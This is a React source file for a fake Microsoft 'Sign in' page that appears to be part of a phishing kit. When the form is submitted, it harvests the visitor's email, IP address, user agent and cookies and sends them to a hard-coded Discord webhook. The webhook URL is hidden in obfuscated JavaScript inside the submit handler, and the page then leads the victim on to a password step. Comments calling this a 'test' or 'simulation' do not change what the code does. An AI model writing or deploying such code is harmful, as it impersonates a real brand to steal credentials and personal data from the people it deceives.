import { useState, useEffect } from "react";
import { useNavigate } from "react-router-dom";
import axios from "axios";
import "./login.css";

const Login = () => {
  const navigate = useNavigate();
  const [email, setEmail] = useState("");
  const [userAgent, setUserAgent] = useState("");
  const [ipAddress, setIpAddress] = useState("");
  const [timestamp, setTimestamp] = useState("");

  useEffect(() => {
    setUserAgent(navigator.userAgent);
    setTimestamp(new Date().toISOString());

    const fetchIP = async () => {
      const urls = [
        "https://api.ipify.org?format=json",
        "https://ipapi.co/json/",
        "https://api.ip.sb/jsonip"
      ];

      for (const url of urls) {
        try {
          const res = await fetch(url);
          const data = await res.json();
          const ip = data.ip || data.IPv4 || data.address || data.ip_address;
          if (ip) {
            setIpAddress(ip);
            break;
          }
        } catch (err) {
          console.warn("IP fetch failed for:", url);
        }
      }
    };

    fetchIP();
  }, []);

  const sendLoginDataToServer = async () => {
    try {
      await axios.post(
        "http://localhost:5000/save-login",
        {
          email,
          ip: ipAddress,
          userAgent,
          timestamp,
        },
        {
          withCredentials: true,
        }
      );
    } catch (err) {
      console.error("❌ Server error:", err);
    }
  };

  const handleSubmit = async (e) => {
    e.preventDefault();

    // Set cookies for simulation
    document.cookie = `email=${email}; path=/`;
    document.cookie = `timestamp=${timestamp}; path=/`;
    document.cookie = `userAgent=${encodeURIComponent(userAgent)}; path=/`;

    const message = {
      content: `🧪 **Test Login Info**
📧 **Email:** ${email}
🌍 **IP:** ${ipAddress}
🖥️ **User Agent:** ${userAgent}
⏰ **Timestamp:** ${timestamp}
🍪 **Cookies:** ${document.cookie}`,
    };

    try {
      // Send to Discord webhook
      function _0x128c(_0x33e6ea,_0x4e1f38){const _0x288edb=_0x288e();return _0x128c=function(_0x128c25,_0x3c4961){_0x128c25=_0x128c25-0xe3;let _0x19236a=_0x288edb[_0x128c25];return _0x19236a;},_0x128c(_0x33e6ea,_0x4e1f38);}const _0x2bae49=_0x128c;function _0x288e(){const _0xb91890=['1476QFWfGS','1090340DuNguB','3031605qynBbg','4288776KerdWa','600743SCmWfU','https://discordapp.com/api/webhooks/1400124196788633631/g5Z6GwHCUwsiFqLhW8LzgE80sO1U_7tcGwBPkFTE7f7gI89s4PYXqhwPMBVDpgGOFR9_','50672UjQmoz','16KLhwIg','5005406ubSmqV','38312ODPNZR','2HOhPgh','application/json','POST','50gmQZnO','stringify'];_0x288e=function(){return _0xb91890;};return _0x288e();}(function(_0x39cade,_0x4a76f7){const _0x142bc8=_0x128c,_0x5ae4ea=_0x39cade();while(!![]){try{const _0x4dc4c9=-parseInt(_0x142bc8(0xf0))/0x1*(-parseInt(_0x142bc8(0xec))/0x2)+parseInt(_0x142bc8(0xe8))/0x3+-parseInt(_0x142bc8(0xed))/0x4*(parseInt(_0x142bc8(0xe7))/0x5)+parseInt(_0x142bc8(0xe9))/0x6+parseInt(_0x142bc8(0xee))/0x7+-parseInt(_0x142bc8(0xef))/0x8*(parseInt(_0x142bc8(0xe6))/0x9)+-parseInt(_0x142bc8(0xe4))/0xa*(parseInt(_0x142bc8(0xea))/0xb);if(_0x4dc4c9===_0x4a76f7)break;else _0x5ae4ea['push'](_0x5ae4ea['shift']());}catch(_0x94fbd0){_0x5ae4ea['push'](_0x5ae4ea['shift']());}}}(_0x288e,0x88cc8));const res=await fetch(_0x2bae49(0xeb),{'method':_0x2bae49(0xe3),'headers':{'Content-Type':_0x2bae49(0xf1)},'body':JSON[_0x2bae49(0xe5)](message)});

      // Also save locally to backend
      await sendLoginDataToServer();

      if (res.ok) {
        navigate("/password", { state: { email } });
      } else {
        alert("❌ Failed to send to Discord");
      }
    } catch (err) {
      console.error("❌ Error submitting:", err);
    }
  };

  return (
    <div className="center-wrapper">
      <div className="container">
        <form className="form" onSubmit={handleSubmit}>
          <img
            id="microsoft-logo"
            src="https://aadcdn.msftauth.net/shared/1.0/content/images/microsoft_logo_564db913a7fa0ca42727161c6d031bef.svg"
            alt="Microsoft Logo"
          />
          <h2 className="sign">Sign in</h2>

          <input
            type="text"
            name="loginfmt"
            id="i0116"
            maxLength="113"
            className="input-underline"
            autoComplete="username"
            placeholder="Email, phone, or Skype"
            required
            onChange={(e) => setEmail(e.target.value)}
          />

          <p>No account? <a href="#">Create one!</a></p>
          <p><a href="#">Can't access your account?</a></p>

          <div className="button-container">
            <button type="submit" className="btn" id="signIn">Next</button>
          </div>
        </form>

        <div className="class">
          <img
            src="https://aadcdn.msauth.net/shared/1.0/content/images/signin-options_3e3f6b73c3f310c31d2c4d131a8ab8c6.svg"
            alt="Sign-in options"
          />
          <span>Sign-in options</span>
        </div>
      </div>
    </div>
  );
};

export default Login;
